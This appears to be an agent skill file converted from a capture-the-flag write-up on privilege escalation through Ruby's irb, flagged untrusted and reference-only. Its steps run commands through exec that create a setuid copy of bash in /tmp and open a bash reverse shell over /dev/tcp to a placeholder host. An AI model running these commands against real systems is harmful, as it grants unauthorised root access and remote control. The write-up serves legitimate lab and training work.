---
id: challenge-irb-privilege-escalation-34d726
name: irb privilege escalation
description: Public write-up for irb privilege escalation.
category: pwn
triggers: [irb privilege escalation, general, unknown, irb, privilege, escalation]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-6cfb02da2df6
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# irb privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6cfb02da2df6.json` (`TECH-A8B2DBF6683F7BE9`)
**Source validation:** `imported`

## When to use

- irb privilege escalation
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
irb

# #q!: Define a string literal
exec %q!whoami!
exec %q!cp /bin/bash /tmp/bash; chmod +s /tmp/bash!
exec %q!bash -c "bash -i >& /dev/tcp/{target_ip}/4444 0>&1"!
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
